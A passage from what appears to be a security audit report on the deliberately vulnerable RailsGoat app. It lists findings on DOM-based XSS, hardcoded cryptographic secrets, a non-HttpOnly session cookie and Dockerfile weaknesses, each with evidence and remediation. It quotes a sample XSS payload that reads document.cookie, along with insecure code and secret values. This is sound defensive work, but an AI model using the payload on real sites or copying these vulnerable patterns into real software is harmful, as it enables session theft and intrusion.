        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
```
- **Explanation**: The script extracts a parameter from the URL's hash fragment (`location.hash`), decodes it, and directly injects it into the DOM using `document.write` without any sanitization or encoding. An attacker can craft a malicious URL (e.g., `https://site.com/login#msg=<img src=x onerror=alert(document.cookie)>`) and trick a victim into clicking it. When the victim loads the page, the malicious script executes in their browser context, allowing the attacker to steal session cookies, perform actions on behalf of the user, or deface the website.

## config/initializers/constants.rb

### [CRITICAL] Hardcoded Cryptographic Secrets in Source Code

- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A salt used for access token generation and an initialization vector (IV) are hardcoded directly in the source code. Anyone with access to the repository (including through a source-code leak, insider threat, or public repo) can extract these values. With the salt, an attacker can forge or brute-force access tokens. With the IV, an attacker can decrypt ciphertexts produced with the corresponding key/IV pair, completely undermining the confidentiality of encrypted data. These secrets should be loaded from environment variables or a secrets manager at runtime.

## config/initializers/key.rb

### [HIGH] Hardcoded Cryptographic Key

- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The application uses a hardcoded, static string as a cryptographic key. Because this value is embedded directly in the source code, anyone with access to the repository (or anyone who can decompile the application) can extract the key. An attacker can use this key to forge valid signatures, decrypt sensitive data, or bypass security controls that rely on this key, leading to a complete compromise of the application's cryptographic protections.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to JavaScript (missing HttpOnly flag)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is configured with `httponly: false`, which means client-side JavaScript (e.g., via `document.cookie`) can read the session cookie. If the application is vulnerable to any Cross-Site Scripting (XSS) flaw, an attacker can inject a script that exfiltrates the session cookie to an external server, leading to full session hijacking. The `HttpOnly` flag should be set to `true` (or omitted, as it defaults to `true` in Rails) to prevent client-side scripts from accessing the cookie.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated Base Image with Known Vulnerabilities

- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is an outdated version with multiple known CVEs (e.g., CVE-2020-25613 heap buffer overflow in REXML, CVE-2021-28965 path traversal in File.open, CVE-2021-31810 FTP command injection, and others). An attacker can exploit these vulnerabilities in the underlying Ruby runtime to achieve remote code execution, information disclosure, or other attacks. The image should be updated to a currently supported Ruby version (e.g., 3.2+).

---

### [LOW] Container Runs as Root (No USER Directive)

- **File**: `openshift-configs/Dockerfile:1-10`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM ruby:2.6.5
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN bundle install --with=openshift
ADD . /myapp
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile never specifies a `USER` directive, so the container process runs as root by default. If an attacker exploits an application-level vulnerability (e.g., RCE), they gain root privileges inside the container, which increases the blast radius of a container escape or lateral movement. A non-root user should be created and the `USER` directive added.
